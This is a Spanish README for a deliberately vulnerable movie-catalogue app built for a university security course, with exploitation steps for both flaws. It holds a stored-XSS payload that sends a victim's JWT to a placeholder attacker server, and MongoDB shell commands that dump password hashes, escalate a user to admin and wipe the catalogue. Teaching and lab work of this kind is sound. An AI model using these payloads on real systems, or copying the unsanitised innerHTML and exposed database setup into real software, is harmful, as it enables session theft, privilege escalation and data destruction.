# Digitalsecurity

Catálogo de películas (Node.js + Express + MongoDB, frontend en JS vainilla)
desarrollado para la asignatura **Seguridad en Entornos de Desarrollo (UCA)**.
Este README documenta las vulnerabilidades intencionales implementadas y los
pasos exactos para explotarlas.

---

## Vulnerabilidad 1 — XSS Almacenado (Stored XSS)

**CWE-79**. Los campos `tagline`, `synopsis` y `cast` de una película se
validan solo por longitud (`backend/src/middleware/validate.js`), sin
sanitizar HTML. El frontend (`frontend/js/detalle.js`) inserta ese contenido
con `innerHTML` en vez de `textContent`:

```js
document.querySelector(".synopsis").innerHTML = movie.synopsis || movie.description;
```

Cualquier script guardado en esos campos se ejecuta en el navegador de
**todo el que visite** la ficha de esa película.

**Precondición**: se necesita una cuenta con rol `seller` o `admin` para
editar películas (el registro normal solo da rol `buyer`). El equipo tiene
sembrada la cuenta `vendedor1` (seller), dueña del catálogo.

### Cómo explotarla

1. Inicia sesión en `Login.html` como `vendedor1` (o cualquier cuenta
   seller/admin).
2. Entra al catálogo, abre una película tuya y haz clic en **Editar**
   (`movie-update.html`).
3. En el campo **Sinopsis** (o Tagline/Reparto), pon un payload que use un
   manejador de evento, ya que `innerHTML` no ejecuta `<script>`:

   ```html
   <img src=x onerror="fetch('https://<servidor-del-atacante>/c?t='+localStorage.getItem('token'))">
   ```

4. Guarda. La petición `PUT /api/movies/:id` acepta el contenido tal cual,
   sin sanitizar.
5. Desde otro navegador (sin sesión, como visitante cualquiera), abre
   `Detalle.html?id=<id-de-la-película>`. El script se ejecuta solo.
   - Si la víctima tiene sesión iniciada, el payload roba su token JWT
     (guardado en el navegador) y lo envía al atacante, permitiendo
     secuestrar su sesión y actuar con sus permisos en la API.
6. Revierte el texto original al terminar la prueba.

---

## Vulnerabilidad 2 — MongoDB expuesto sin autenticación

**CWE-306 / CWE-284** ("puertos abiertos innecesarios"). En
`docker-compose.yml` el servicio `mongo` no define
`MONGO_INITDB_ROOT_USERNAME`/`PASSWORD`, así que el contenedor arranca
**sin autenticación**, y además publica `"27017:27017"` (enlazado a
`0.0.0.0`, no solo a `localhost`). El firewall permite ese puerto desde
cualquier origen. Esto se salta por completo el JWT y el RBAC de la API.

### Cómo explotarla

1. Desde cualquier equipo con conectividad a la VM (red Tailscale), conecta
   con un cliente Mongo. Si no tienes `mongosh` instalado, usa un contenedor
   desechable:

   ```bash
   docker run --rm -it mongo:7 mongosh "mongodb://<IP-de-la-VM>:27017"
   ```

2. Lista bases y entra a la del proyecto:

   ```js
   show dbs
   use <nombre-de-la-base-de-datos>
   ```

3. **Lectura no autorizada** — vuelca todos los usuarios, incluyendo hashes
   bcrypt de contraseñas:

   ```js
   db.users.find().pretty()
   ```

4. **Escalación de privilegios** (impacto real, no solo lectura) — cambia el
   rol de un usuario directo en la base, saltándose el control RBAC que la
   API sí aplica en `backend/src/routes/admin.js`:

   ```js
   db.users.updateOne({ email: "c1@mail.com" }, { $set: { role: "admin" } })
   ```

   Esa cuenta ahora puede entrar a `Admin-Usuario.html` con privilegios de
   administrador.

5. (Opcional, para mostrar impacto de integridad/DoS) borrar el catálogo:

   ```js
   db.movies.deleteMany({})
   ```

6. Revierte los roles/datos modificados al terminar la demo.
